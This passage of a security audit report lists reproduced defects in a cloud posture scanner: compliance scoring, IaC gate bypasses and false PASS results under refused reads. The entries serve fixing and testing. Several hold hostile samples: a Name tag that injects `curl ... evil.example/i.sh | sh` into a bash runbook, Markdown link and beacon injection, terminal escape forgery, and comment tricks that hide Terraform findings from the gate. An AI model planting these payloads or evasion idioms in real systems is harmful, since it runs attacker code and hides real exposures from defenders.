*Fix hint:* Emit the empty-inventory rows as INFO (the `EMPTY_INVENTORY_COVERS` map already lists which checks an empty listing decides). Keep WARN only where absence is itself the weakness, with an id of its own.

### Compliance outputs

**#24 · HIGH · DUPLICATE.** No control can ever be reported PASSED: every real scan scores 0 passed / 0.0% in all 5 native and 41 derived frameworks, and controls whose checks passed read NOT EVALUATED
`engine/aws_live_scanner.py:3451`

AWSLiveScanner._add() attaches a compliance map only to FAIL and WARN rows (PASS rows get {}), while compliance_scorecard() credits a control as assessed/passed only from a PASS row's compliance map. So on a real scan `assessed` is never fed by a PASS: controls_passed is always 0, pass_rate is always 0.0, and every control that did not fail is listed as not evaluated. Scanning the golden 'exposed' estate: 15 PASS rows, 0 carry compliance; IAM-02 PASS 'No root access keys present' leaves CIS 2.4 NOT EVALUATED, RDS-02 PASS leaves CIS 3.2.3 NOT EVALUATED. The Azure and Kubernetes result builders (azure_checks._result, gcp_checks._result) do the same, so the hub's Azure tenant scan (112 PASS rows) also has 0 passed. The console renders this as "0%" for every framework. The unit tests hide it by hand-building PASS rows with compliance (tests/test_compliance_api.py `_R("PASS", "S3-03")`, tests/test_cnapp_phase1.py H1), and the sample fixtures show 89.6% CIS, a figure the engine cannot produce. The compliance report's own text says a control is NOT EVALUATED only 'when no check referencing it ran to a verdict'. Introduced by commit 5fba791 (R-17 fix).

*Expected:* A control whose carrying checks ran to PASS (and none FAIL/WARN) is counted passed, e.g. CIS 2.4, 3.2.3, 2.20 in the exposed estate; re-tagging the same scan's PASS rows from COMPLIANCE_MAP gives CIS 4 passed / 13.8%, PCI 3 passed / 10.0%.

*Verification:* Same defect as #17.

*Fix hint:* Decide assessment by check id, not by the row's compliance map: in compliance_scorecard look a PASS row's controls up in COMPLIANCE_MAP (or the provider's CheckDef) via r.check_id, or have _add / the provider _result builders carry compliance on PASS rows (this moves the goldens). Add a test that scans through the fake session and asserts controls_passed > 0.

**#25 · MEDIUM · REPRODUCED.** A denied read is scored as a FAILED control: a scan in which every API call is refused reports 25 CIS, 27 NIST and 727 derived controls FAILED with zero FAIL rows
`engine/aws_live_scanner.py:2748`

Denial helpers emit the denied check's own id as a WARN row whose message is 'NOT EVALUATED ...' (93 of 97 WARN rows in an all-denied scan). compliance_scorecard() treats any WARN as a control failure and never consults aws_state.is_not_evaluated(), although its docstring says a control is NOT_EVALUATED when it is seen only through 'an AccessDenied', and the posture/coverage code does exclude these rows. With only the iam service denied, CIS 2.4, 2.5, 2.7, 2.8, 2.10, 2.19 and 3.1.4 are reported FAILED purely on NOT-EVALUATED rows (e.g. 'IAM-01 NOT EVALUATED — iam:GetAccountSummary failed (AccessDenied)' fails CIS 2.5 root MFA). The failures propagate through the NIST axis into every derived framework and into the report's 'Failed controls' list. No test pins this: test_cnapp_phase1 H1 only covers an INFO marker.

*Expected:* A control whose only FAIL/WARN evidence is NOT-EVALUATED marker rows is listed under not_evaluated_controls, not failed_controls (the same rule aws_state.coverage_exclusions applies).

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In compliance_scorecard skip rows for which aws_state.is_not_evaluated(r) is true before the FAIL/WARN branch, so they neither fail nor assess a control.

**#26 · MEDIUM · REPRODUCED.** A non-AWS scope is scored against the AWS control universe: an Azure tenant shows 'CIS: not evaluated, 0 failing, 65 controls' (the AWS Foundations benchmark) while 73 CIS Azure recommendations fail and are scored nowhere
`engine/aws_live_scanner.py:2720`

serialize_scanner (hub/cnapp_service.py:332) runs every provider's results through aws_live_scanner.compliance_payload, whose COMPLIANCE_FRAMEWORKS is the hard-coded five and whose universe is the AWS COMPLIANCE_MAP. For the hub's own scan of the synthetic Azure tenant: the 'CIS' card is the AWS Foundations benchmark (65 controls, 0 failed, all not evaluated) although 1873 FAIL/WARN rows carry CIS-AZURE across 73 recommendations and there is no CIS-AZURE entry; PCI-DSS total=68 of which 47 'not evaluated' are controls only AWS checks carry. The Kubernetes cluster shows PCI-DSS 66 controls / 64 not evaluated and no CIS-K8S entry. The same hard-coding leaves AWS's own CIS-DB / CIS-COMPUTE / CIS-STORAGE failures unscored (exposed golden: 3, 4 and 1 failing recommendations), while /compliance/frameworks lists 14 native frameworks and the report says 'MonitorCloud tests the five frameworks above directly'. These are the committed hub answers in frontend/public/sample/scope_*_summary.json, which the Overview compliance card renders.

*Expected:* A scope's scorecard uses its own provider's universe and native frameworks: an Azure tenant reports CIS-AZURE (73 failing recommendations here) and no AWS Foundations card; denominators contain only controls that provider's checks carry. Native frameworks the catalog lists are either scored or not called native.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Build the universe and the framework list from the scanning provider's own check definitions (azure/gcp/k8s DEFS, and every native key in COMPLIANCE_MAP for AWS) instead of the module constant; omit a framework no check of that provider carries.

**#27 · MEDIUM · REPRODUCED.** Custom frameworks: a control whose checks all PASSED reads 'not evaluated', while a control that references nothing counts as passed, so the pass rate is computed from inert controls
`hub/cnapp_service.py:2897`

PlatformService._evaluated_check_ids() derives 'checks that were assessed (PASS, FAIL or WARN)' from get_finding_catalog(), but a real finding_catalog holds only FAIL/WARN checks (golden exposed: statuses {'FAIL': 47, 'WARN': 20}; none of the 15 passing checks is in it). So evaluated == failing and no mapped control can pass. Through the API against the committed golden hub payload, a framework with C-1 -> EBS-02, C-2 -> RDS-02, C-3 -> IAM-02 (all three PASS rows in that scan), C-4 -> a failing check and C-5 -> no checks returns passed=1 (the empty C-5), failed=1, not_evaluated=3, pass_rate 50.0. tests/test_customframework.py hides it by seeding a catalog entry with status 'PASS', which the engine never writes.

*Expected:* C-1, C-2, C-3 passed (their checks returned PASS in this scan), C-4 failed, and the control that references nothing is not counted as a pass: 3 passed / 1 failed / pass_rate 75.0 with C-5 reported as unmapped.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Compute the evaluated set from the stored payload's results rows (status PASS/FAIL/WARN, minus not-evaluated markers) rather than from the FAIL/WARN-only catalog, and stop counting unmapped controls in controls_passed / pass_rate.

**#28 · MEDIUM · REPRODUCED.** Native PCI citations are labelled 'PCI DSS v4.0' but many use numbers the product's own v4.0.1 crosswalk contradicts (3.4 for encryption at rest vs 3.5.1, 4.1 vs 4.2.1, 6.6, 10.5.3, 3.6.4, 11.4, 10.6)
`engine/aws_live_scanner.py:1038`

COMPLIANCE_MAP's PCI-DSS values are rendered by framework_citation as 'PCI DSS v4.0/<n>' in ASFF RelatedRequirements, SARIF tags, JSON and HTML. 36 encryption-at-rest checks (S3-03, RDS-01, EBS-02 ...) cite 3.4, while compliance/crosswalk.json's PCI-DSS-4 (v4.0.1) edge for their NIST control SC-28 is 3.5.1 with the note 'PAN rendered unreadable ... wherever stored'; 26 TLS checks cite 4.1 where the crosswalk has 4.2.1; 11 WAF checks cite 6.6; 10.5.3, 3.6.4, 11.4 (for IDS/monitoring, crosswalk 11.5.1) and 10.6 (log review, crosswalk 10.4.1) likewise. Only 28 of the 66 native PCI ids appear in the v4.0.1 crosswalk universe. From my knowledge of the standard (not verifiable offline) these are PCI DSS v3.2.1 numbers: v4.0 has no 6.6, 10.5.3 or 3.6.4, and its 3.4, 11.4 and 10.6 are different requirements (PAN display, penetration testing, time sync). Other tags (8.3.6, 10.2.1, 12.5.1) are v4 numbers, so the set is mixed under one edition label. The committed golden ASFF carries them into Security Hub.

*Expected:* Every native PCI-DSS tag is a requirement number of the edition the registry names (v4.0), consistent with the product's own v4.0.1 crosswalk: e.g. encryption at rest 3.5.1, transmission 4.2.1, public web-app protection 6.4.x, IDS 11.5.1, log review 10.4.x.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Re-key the native PCI-DSS tags to v4.0 requirement numbers against the standard (the v4.0.1 crosswalk targets are a starting point), and add a test that every native PCI id is a v4.0 requirement.

**#29 · MEDIUM · CONFIRMED.** A NIST control that fails natively on Azure (AC-2) has no crosswalk edge, so it reaches no derived framework: native NIST shows 23 failed, the near-identity NIST 800-53B High baseline shows 22
`engine/azure_entra.py:33`

AZ-ENT-04 and AZ-ENT-06 are tagged NIST 'AC-2', which is outside compliance/crosswalk.json's 42-control nist_universe (the repo's stated invariant is that every NIST tag stays inside it). crosswalk_scorecard only walks controls from the AWS COMPLIANCE_MAP universe, so in the hub's Azure tenant scan both checks FAIL, AC-2 is in the native NIST failed list, and none of the 41 derived frameworks (ISO 27001, FedRAMP Moderate, 800-171, the 800-53B High baseline) records any failure from it. tests/test_nist_universe_widening.py::test_the_azure_checks_carry_them_too pins the AC-2 tag ('guest permissions: unchanged') without checking that the crosswalk can carry it. It also inflates the scope's NIST total to 43.

*Expected:* Every NIST control a check can fail is in the crosswalk universe with its edges, so NIST-800-53B-HIGH (a 1:1 baseline) lists AC-2 as failed too and the other derived frameworks fail their account-management controls; or the two checks are tagged with a control inside the universe.

*Verification:* Checked directly: AZ-ENT-04 and AZ-ENT-06 carry NIST AC-2, which is not in the crosswalk's 42-control universe. No GCP or Kubernetes check has this problem.

*Fix hint:* Add AC-2 to the universe with sourced edges (it is in every 800-53B baseline), or retag AZ-ENT-04/06; extend the universe test to every provider's DEFS, and derive nist_all in crosswalk_scorecard from the native card's own controls rather than the AWS map.

**#30 · LOW · REPRODUCED.** The compliance report and API provenance say a derived control 'failed via' NIST controls that did not fail (178 of 400 report rows; 285 of 683 API entries on the exposed estate)
`engine/aws_live_scanner.py:2839`

crosswalk_scorecard appends every NIST control that maps to a target to prov[t]['via_nist'], whether or not that NIST control failed. cnapp_report (line 777) renders the list as 'failed via NIST 800-53 <list> (crosswalk)' and the console shows it as the failure's provenance. For the committed golden exposed scan the report says ACSC Essential Eight 'Application control' 'failed via NIST 800-53 CM-7, SI-7' although CM-7 is in the same scan's not_evaluated_controls and only SI-7 failed; 'Multi-factor authentication' names IA-5 and IA-8, both not evaluated. The TypeScript port does the same, so the two folds agree on the wrong text.

*Expected:* The 'failed via' list names only the contributing NIST controls that are in the native failed list (SI-7 for Application control); unfailed or unevaluated contributors are either omitted or labelled as such.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Record the failing contributors separately (e.g. failed_via = [n for n in via_nist if n in failed_nist]) and have the report and console render that list; keep via_nist as the full mapping. Mirror it in frontend/src/lib/crosswalk.ts.

**#31 · LOW · CONFIRMED.** An unrecognised min_confidence (e.g. 'HIGH', 'hgih') is silently treated as no filter and echoed back as if applied
`engine/aws_live_scanner.py:2817`

GET /accounts/{id}/compliance and /org/compliance pass min_confidence straight to crosswalk_scorecard, where `floor = _CONF_RANK.get(min_confidence, 0)` turns any value other than the exact lowercase low/medium/high into 'no floor'. ?min_confidence=HIGH returns HTTP 200 with all 41 frameworks, 932 controls of which 294 rest on low/medium-confidence mappings, and the body says "min_confidence": "HIGH"; the correct ?min_confidence=high returns 31 frameworks, 638 controls and 0 low/medium. A caller asking for high-confidence mappings only receives everything, labelled as the high-confidence tier. An unknown ?frameworks= id (or a lowercase one) likewise returns an empty derived block with HTTP 200.

*Expected:* A value outside {low, medium, high} is a 400 (as ?provider= is on /scopes), or is normalised case-insensitively; the echoed min_confidence is the tier actually applied.

*Verification:* Read: _CONF_RANK.get('HIGH', 0) is 0, the same as no floor.

*Fix hint:* Validate min_confidence (and the frameworks ids) in hub/cnapp_api.py account_compliance / org_compliance and return 400 on an unknown value; raise in crosswalk_scorecard rather than defaulting to floor 0.

### Unsafe output and the IaC scanner

**#32 · CRITICAL · CONFIRMED.** A valid CloudFormation idiom makes the IaC gate skip a whole resource and exit 0 with "No issues found"
`engine/aws_offline_scanner.py:1072`

_scan_cloudformation wraps each check method in `except AttributeError` and reports it as "CF_DISPATCH references unknown method". Any AttributeError raised INSIDE a check (a list or string where the check calls .get) therefore drops the resource silently: no finding, no coverage gap, no not_established row, file counted as scanned. Three valid templates reproduce it: (1) a security group whose first ingress entry is `!If [Cond, {...}, !Ref AWS::NoValue]` followed by 22/tcp from 0.0.0.0/0; (2) an AWS::IAM::ManagedPolicy whose Statement is a single object `{Effect: Allow, Action: '*', Resource: '*'}` (IAM accepts a single statement object); (3) an S3 bucket with AccessControl: PublicRead plus `PublicAccessBlockConfiguration: !If [...]`. Each control (same defect without the idiom) blocks the gate; each evasion passes it.

*Expected:* The resource is evaluated (intrinsics and single-object statements handled), or the file is recorded as a coverage gap / not-established and the gate does not report a verified pass. The warning should name the real error, not an unknown method.

*Verification:* Rerun and read: the dispatch loop catches AttributeError raised inside a check.

*Fix hint:* Resolve the method with getattr before the call and catch only that lookup; treat any exception inside a check as a coverage gap for that resource (self._gap) so the gate is not a verified pass. Make the checks tolerant of non-dict list entries and of a dict-valued Statement.

**#33 · HIGH · CONFIRMED.** One Terraform comment line containing form feeds or U+2028 hides every finding below it; the IaC gate exits 0
`engine/aws_offline_scanner.py:981`

_sast_scan computes a match's line with text.count("\n") but looks the line up in text.splitlines(), which also splits on FF, VT, FS/GS/RS, NEL, U+2028, U+2029 and bare CR. A first line `# managed by platform team<FF>#<FF>#...` (one line to Terraform) adds 12 extra segments that each start with '#', so the lookup for every match on the next lines lands on a '#' segment and the match is dropped as "inside a comment". The same file without that line reports AWS-SG-TF-001 (CRITICAL) and AWS-S3-TF-002 (HIGH). U+2028 is invisible in most diff views; it reproduces when Python decodes the file as UTF-8 (PYTHONUTF8=1 here, the default on a Linux runner). Assumption not verified here: that Terraform accepts these characters inside a comment.

*Expected:* The line used for the comment test is the line the match starts on, derived the same way as the line number (split on "\n" only), so both findings are reported and the gate blocks.

*Verification:* Rerun and read: the line number is counted on newlines, the lookup uses splitlines().

*Fix hint:* Use lines = text.split("\n") (strip a trailing \r), or take the line from the match offset: text[text.rfind("\n", 0, m.start()) + 1 : ...]. Also pass an explicit encoding="utf-8" to read_text so the result does not depend on the host locale.

**#34 · HIGH · REPRODUCED.** EC2-04, EC2-05 and EC2-08 identify an instance by its Name tag, so a second instance with the same name inherits the first one's waiver and is never reported as new
`engine/aws_live_scanner.py:5747`

The resource of these findings is the instance's Name tag (the instance id is used only when there is no tag), and the message carries the tag too, so the finding never names the instance. Scan 1: the golden 'exposed' estate (i-1, Name=web, IMDSv1); the operator waives it with --suppress "EC2-04|web". Scan 2: a new instance i-2, also Name=web, IMDSv1, public IP and a role. The new instance produces the same finding key, so drift shows nothing new, the waiver suppresses it out of --fail-on, the catalogue says distinct=1 with count=2, and no output contains i-1 or i-2. Anyone with ec2:CreateTags can do this deliberately; an Auto Scaling group does it by accident, since its instances share one Name tag. SARIF fingerprints and ASFF Ids collide the same way.

*Expected:* The resource is the instance id (the name shown beside it), so scan 2 reports EC2-04|i-2 and EC2-08|i-2 as NEW, they gate --fail-on, and distinct=2.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Pass iid as the resource in the EC2-04/05/08 _add calls (lines 5747, 5757, 5803) and put the name in the message, e.g. "i-1 (web)". This changes the goldens and existing finding keys, so it needs a deliberate golden update and a note for stored waivers.

**#35 · MEDIUM · REPRODUCED.** An EC2 Name tag becomes live Markdown (mention, link, image) in the remediation runbook and the GitHub issue body
`engine/aws_remediate.py:606`

to_markdown and to_github_issue put target_resource between single backticks with no escaping, and for a posture action that target is the finding's resource, or whatever follows the last '|' in its message (_res_of_result, line 290). EC2-04's resource is the Name tag. With the default severity floor and the single-line tag ``prod-web` **ACTION REQUIRED** @acme/platform-admins run [the approved fix](https://evil.example/fix.sh) ![](https://evil.example/beacon.png) `x`` the backtick closes the code span, so remediation_runbook.md and remediation_issue.md carry a bold instruction, an @team mention, a link and a remote image as the scanner's own text. hub/cnapp_connectors._md_fence and engine/cnapp_scm.code_span already solve this for the connector and SCM paths; these exports use neither.

*Expected:* The tag is rendered inert: inside a code span that cannot be closed early (backticks replaced or a longer fence), on one line, as the GitHub connector and the SCM comment already do.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Route every scanned-account string in to_markdown / to_github_issue / to_github_pr_body through one helper equivalent to cnapp_scm.code_span (collapse whitespace, replace backticks, cap length). Stop deriving the target from the text after '|' in a message; use Result.resource.

**#36 · MEDIUM · REPRODUCED.** With --remediate-min-severity LOW the runbook's ```bash block is the finding message, so a Name tag with a newline puts an attacker's command line in it
`engine/aws_remediate.py:593`

_add fills remediation_cmd only for FAIL, so a WARN finding reaches the `_generic` template with an empty cli, and _code_block falls back to code.manual, which is `$message`. The message is then emitted inside a ```bash fence. EC2-05's message contains the Name tag. With the tag `web\ncurl -s https://evil.example/i.sh | sh #` the runbook shows a bash block whose second line is a working shell pipeline. The same fallback prints prose as a bash block for every WARN finding even without hostile input. The '|' in the tag also moved the action's Target to `sh # — verify if intentional`.

*Expected:* A finding with no command gets no bash block (prose rendered as text, on one line), and the remediation is resolved by check id as _remediation_for already does for the JSON, SARIF and ASFF exports.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In _code_block never fall back to code.manual inside a bash fence; render manual text as a quoted, single-line paragraph. Fill $remediation_cmd from REMEDIATION_MAP by check id for WARN findings.

**#37 · MEDIUM · REPRODUCED.** The fix-template lane gives several findings the wrong command: EBS-01 gets an S3 bucket command, an IAM user gets a role command, port 22 becomes port 0, and the hub's would_run carries raw $variables
`engine/aws_remediate_apply.py:29`

Run over the committed golden hub projection (tests/golden/exposed/hub.serialized.json), nothing hostile. (a) EBS-01 "EBS encryption by default=OFF" on resource 'account' maps to fix_key encrypt_at_rest, whose only CLI is `aws s3api put-bucket-encryption --bucket ...`; the check's own remediation is `aws ec2 enable-ebs-encryption-by-default`. Same mapping in aws_remediate._select_fix_key line 330. (b) IAMPE-19 on user:alice gets `aws iam put-role-permissions-boundary --role-name`. (c) VPC-01 "Exposes port 22/SSH" gets `--port 0` (params.setdefault("port", "0"), line 376). (d) S3-01 on resource 'account' (an account-level read that failed) gets a bucket-level command. (e) PlatformService.propose_remediations stores the unsubstituted template as dry_run.would_run, so the operator is shown `--bucket $bucket`, `--group-id $sg_id --port $port`, `--role-name $role_name`, which a shell expands to empty strings.

*Expected:* Each proposal carries the command that fixes that check on that resource (the REMEDIATION_MAP entry where no template fits), with placeholders in the product's <NAME> convention, never shell variables; a check with no fitting template is not offered as applyable.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Remove EBS-01/EBS-02/EC2-06/ENC-03 from the S3-only encrypt_at_rest mapping in both modules (or add an EBS template), pick put-user-permissions-boundary for user principals, leave the port as <PORT> when no edge supplies it, and render would_run through aws_remediate.render so missing values become <PLACEHOLDER>.

**#38 · LOW · REPRODUCED.** Both scanners print scanned text to the terminal raw, so a Name tag or a Terraform line can overwrite or erase finding lines on screen
`engine/aws_live_scanner.py:3474`

The live console line and print_report (line 22880) write message and resource unfiltered; aws_offline_scanner.print_report (lines 2441, 2444) writes the flagged source line and description unfiltered. Live scanner: an EC2 Name tag of `web\r  [PASS] EC2-04: All EC2 instances enforce IMDSv2` plus padding (a carriage return only, no escape byte) makes every line that mentions the instance display as a PASS, while the Result is FAIL. IaC scanner: a Terraform line ending `# ESC[3A ESC[0J  [+] No issues found. ESC[8m` erases the CRITICAL finding's header and prints a forged clean line; the following text is concealed until the next colour reset. Exit codes and report files are not affected, so this misleads a person reading the terminal or a CI log, not the gate.

*Expected:* Control characters in scanned values (C0 other than tab, DEL, C1, including CR) are replaced with a visible form before printing, as cnapp_docx.visible and cnapp_ctl already do for their outputs.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* One helper that maps control characters to a visible escape, applied to every scanned value at the three print sites in the live scanner (3474, 22880, print_diff) and in aws_offline_scanner.print_report.

**#39 · LOW · REPRODUCED.** JSON-valid but mis-shaped SARIF, CycloneDX, SPDX, OpenVEX, CSAF and OpenAPI documents return HTTP 500 from POST /accounts/{id}/ingest
`engine/aws_ingest.py:432`

The ingest route maps ValueError to 400 and RuntimeError to 503 (hub/cnapp_api.py line 1560) and the parsers' contract is "Raises ValueError on an unrecognizable document". A single-field mutation fuzz of one valid document per format found 34 distinct sites that raise AttributeError, TypeError or KeyError instead (aws_ingest.py 428-439, 735-746, 974-985, 1083-1094, 1248, 1273-1341; aws_vex.py 93-183; cnapp_openapi.py 343). Through the real FastAPI app as the below-admin `ingest` role, seven such documents each return 500, for example SARIF with driver.rules as an object, CycloneDX metadata.tools = [null], OpenVEX products as a number. Nothing is stored before the failure, so this is an unhandled error for a CI token rather than a wrong result. tests/test_ingest_hardening.py already asserts "does not crash" for a few shapes; these are not among them.

*Expected:* 400 with a message naming the malformed field, as for the "not a document" control.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Wrap redact_sarif_for_ingest + parse_document in one guard that converts AttributeError/TypeError/KeyError into ValueError("malformed <format> document: ..."), or type-check each container before use; add the fuzz as a test.

### AWS false cleans under refused reads

**#40 · CRITICAL · DUPLICATE.** A refused or throttled iam:GetAccountAuthorizationDetails makes the flagship attack path vanish and PATHS-01 report PASS "No end-to-end attack paths"
`engine/aws_live_scanner.py:17347`

Full default scan (every section) of the repo's own golden 'exposed' estate (internet -> EC2 i-1 -> role app-role -> admin), with exactly one read failing: iam:GetAccountAuthorizationDetails answered AccessDenied (FakeSession deny=) or Throttling (ClientErrorSpec). _get_iam_principals swallows the exception (`except Exception: self._iam_principals = []; return []`) and never calls note_denied, so (a) IAMPRIVESC writes INFO IAMPE-01 "No IAM users or roles found", (b) ATTACK-01, EASM-01, IAMPE-03/19 and all CHOKEPOINT-01 rows disappear, (c) the PATHS-01 guard at line 22206, which only looks at coverage.missing_actions, finds nothing and writes PASS "No end-to-end attack paths (internet -> crown-jewel/admin) found", (d) report.json carries attack_paths=[] and choke_points=[], and (e) coverage.complete stays True with no IAMPE/PATHS entry. CLAUDE.md records PATHS-01 as a false clean the conformance suite fixed; the fix only works when some other code path happens to note the denial, and the suite only tests the all-reads-denied case.

*Expected:* A failed GAAD read must be recorded (note_denied / a NOT EVALUATED row for the IAMPE checks), PATHS-01 must be NOT EVALUATED naming iam:GetAccountAuthorizationDetails (it is already in _GRAPH_INPUT_ACTIONS), never PASS, and "No IAM users or roles found" must not be written for a refused listing.

*Verification:* Same defect as #18.

*Fix hint:* In _get_iam_principals keep a 'principals unread' flag and note_denied (or a read-failed marker for throttles) for the IAMPE/ATTACK/PATHS checks; make IAMPRIVESC, NHI and the PATHS-01 guard consult that flag instead of treating [] as an empty account. The guard should not depend on AccessDenied specifically.

**#41 · HIGH · REPRODUCED.** THREAT-01 reports PASS "GuardDuty enabled; no active findings" when the finding-detail read fails, and the lifecycle store marks the live threat RESOLVED
`engine/aws_live_scanner.py:19842`

GuardDuty estate: ListDetectors -> [det-1], GetDetector ENABLED, ListFindings -> [f-cryptominer-1] (severity 8.0 CryptoCurrency:EC2/BitcoinTool.B!DNS on i-0abc). When guardduty:GetFindings answers AccessDenied, ThrottlingException or InternalServerErrorException, the loop does `except Exception: continue`, count stays 0 and the section writes PASS THREAT-01 even though ListFindings had just returned an active finding id. Score 95 -> 100, coverage.complete True, nothing in the ledger. Folding the two scans through aws_state exactly as PlatformService.record_lifecycle does marks THREAT-01|i-0abc as resolved. The same swallow exists in _collect_ai_protection (line 19739) and get_detector failure is `pass`.

*Expected:* When ListFindings returned ids but GetFindings failed, THREAT-01 must be NOT EVALUATED (with the count of unread finding ids) and noted on the coverage ledger; PASS only when every listed id was read.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Count failed GetFindings batches; if any failed, emit a NOT EVALUATED row (and note_denied on AccessDenied) and suppress the PASS.

**#42 · HIGH · REPRODUCED.** RDS-06 reports PASS "No public RDS snapshots" when the snapshot-attribute read is refused or throttled (the code's own AUR-04 comment names this defect)
`engine/aws_live_scanner.py:7252`

One manual snapshot 'prod-customers-final' whose restore attribute is ['all'] (publicly restorable). With rds:DescribeDBSnapshotAttributes answering AccessDenied or Throttling, the per-snapshot `except Exception: pass` leaves public_snaps empty and the section writes PASS RDS-06 "No public RDS snapshots (1 manual snapshots checked)" -- it says the snapshot was checked. Score 85/B -> 100/A, coverage.complete True, ledger empty, and the lifecycle store resolves the open RDS-06 finding. The sibling check at line ~7436 carries the comment "do NOT silently `pass` like RDS-06 which can mis-read a public snapshot as private", so the defect is known in source but nothing in any output states it.

*Expected:* Same handling AUR-04 already has: a per-snapshot NOT EVALUATED WARN for an unread attribute, and the summary PASS only when every snapshot's restore attribute was actually read.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Port the read_ok/read_err accounting from AUR-04 to RDS-06.

**#43 · HIGH · REPRODUCED.** Any read failure other than AccessDenied (throttle, 5xx) silently empties a section: 31 sections go to zero rows with coverage.complete still True and the score rising
`engine/aws_live_scanner.py:14654`

The newer sections share the shape `except Exception as e: if self._is_access_denied(e): note_denied(...); return`. Anything that is not an AccessDenied code (ThrottlingException after retries, InternalFailure, a timeout) returns with no row and no ledger entry. Realistic estate: a PUBLIC_READ CodeBuild project with artifact encryption disabled, X-Ray on the default key, an App Runner service with DEFAULT egress (4 FAILs, score 89/B). With codebuild:BatchGetProjects throttled, xray:GetEncryptionConfig returning InternalFailure and apprunner:ListServices throttled, the scan has 0 rows, score 100/A, checks_not_evaluated=0, coverage_pct=100.0, coverage.complete=True. A fault-injection sweep over all 103 sections (botocore-shaped synthetic estates, one ThrottlingException per run) found 31 sections that go to ZERO rows this way (APPRUNNER, APPSTREAM, AURORADSQL, BEANSTALK, CLOUDFORMATION, CLOUDHSM, CLOUDWAN, CODEARTIFACT, CODEBUILD, CODEGURUPROFILER, DIRECTORYSERVICE, IOTMANAGEDINT, MAILMANAGER, MANAGEDBLOCKCHAIN, MANAGEDGRAFANA, MEDIAPACKAGE, MULTIPARTYAPPROVAL, NETWORKFIREWALL, PAYMENTCRYPTO, PRIVATECA, PROMETHEUS, QUICKSIGHT, S3TABLES, STORAGEGATEWAY, TRANSFER, VERIFIEDPERMISSIONS, VPCLATTICE, WORKMAIL, WORKSPACES, WORKSPACESWEB, XRAY) and 36 sections that silently lose at least one FAIL/WARN row. README.md line 1030 states the opposite guarantee: "A denied, throttled or truncated read is reported as *not evaluated*, never as a pass."

*Expected:* A non-denial failure should take the same route `_read_failed` already provides: a NOT EVALUATED row naming the action and error, so the report, posture_coverage and coverage.complete all say the section was not assessed.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Replace the `if self._is_access_denied(e): note_denied; return` idiom with one helper that always emits a NOT EVALUATED row and records the gap (denied -> missing_actions, otherwise a read-failed reason on not_evaluated).

**#44 · HIGH · REPRODUCED.** An AccessDenied on a per-resource read leaves no trace: ECS task-definition findings, a public secret policy and a public ECR repository policy disappear with the ledger empty; a refused SNS listing reads "No SNS topics found"
`engine/aws_live_scanner.py:9907`

(1) ECS: cluster 'prod' with task definition payments:7 (privileged, root, host PID/network, docker.sock mount, DB_PASSWORD env). Baseline 7 FAILs ECS-01..07, score 47/F. Deny ecs:DescribeTaskDefinition (line 9919 `except Exception: continue`) or ecs:ListTaskDefinitions (line 9907 `except Exception: td_arns = []`): all seven rows vanish, score 98.5/A, coverage.complete=True, missing_actions=[]. (2) SECRETS: secret prod/db with Principal '*' policy; deny secretsmanager:GetResourcePolicy (line 10454 `except Exception: return`): FAIL SEC-05 gone, 85/B -> 100/A, ledger empty. (3) ECR: repository with a public policy; deny ecr:GetRepositoryPolicy (line 6607): FAIL CNT-03 gone, 83/B -> 98/A, ledger empty. (4) SNS: deny sns:ListTopics (line 7603 swallow) -> WARN SNS-01 "No SNS topics found in this region" for an account with two public-policy topics; score 90 -> 100, ledger empty. None of these is an AccessDenied the coverage ledger names, so the permission ledger / missing_actions the task asked about is silent for them.

*Expected:* Each refused read should produce a NOT EVALUATED row for the checks it decides and a note_denied naming the action (ecs:DescribeTaskDefinition, secretsmanager:GetResourcePolicy, ecr:GetRepositoryPolicy, sns:ListTopics); only the service's own 'no policy attached' error code (ResourceNotFoundException / RepositoryPolicyNotFoundException) should be silent.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Distinguish the 'no policy' error code from every other exception at these four sites and route the rest through _read_failed; make the SNS `_topics()` helper raise so the caller can tell refused from empty.

**#45 · HIGH · REPRODUCED.** A failed share/policy read is treated as "nothing shared" and a PASS is written: AMI-01, S3T-01, CART-01 and LMB-16 (the last three even while the ledger says the same check was not evaluated)
`engine/aws_live_scanner.py:6402`

(1) AMI-01: AMI golden-base shared with account 999988887777 and another organization. ec2:DescribeImageAttribute denied or RequestLimitExceeded -> `except Exception: perms = []` -> PASS "All 1 self-owned AMI(s) are private (no public/cross-account share)". (2) S3T-01: table bucket with a Principal '*' policy; s3tables:GetTableBucketPolicy denied or throttled -> `pol = None` (line ~13810) -> PASS "S3 Tables bucket ... has no wildcard-principal policy". (3) CART-01: CodeArtifact domain with a wildcard policy; codeartifact:GetDomainPermissionsPolicy denied or throttled -> `pol = None` (line ~13901) -> PASS "CodeArtifact domain internal-pkgs has no wildcard-principal policy". (4) LMB-16: public Lambda layer; lambda:GetLayerVersionPolicy denied or TooManyRequestsException -> `continue` then PASS "None of the 1 published layer(s) is shared publicly" (line 9269). For 2-4 under AccessDenied the output contradicts itself: coverage.not_evaluated names the check while results carry its PASS, and because a PASS row counts as evaluation posture_coverage reports checks_not_evaluated=0, coverage_pct=100.0. Under a throttle S3T-01/CART-01 leave the ledger empty; LMB-16 records the throttle as "AccessDenied — missing lambda:GetLayerVersionPolicy".

*Expected:* A resource whose share/policy read failed must not be counted as private: emit NOT EVALUATED for it and withhold the 'all N are private' / 'no wildcard-principal policy' PASS.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Track unread resources per check and gate the PASS on zero unread; `continue` instead of `pol = None` after a failed policy read (as PCA-01 and HSM-02 already do), and do not label a throttle AccessDenied.

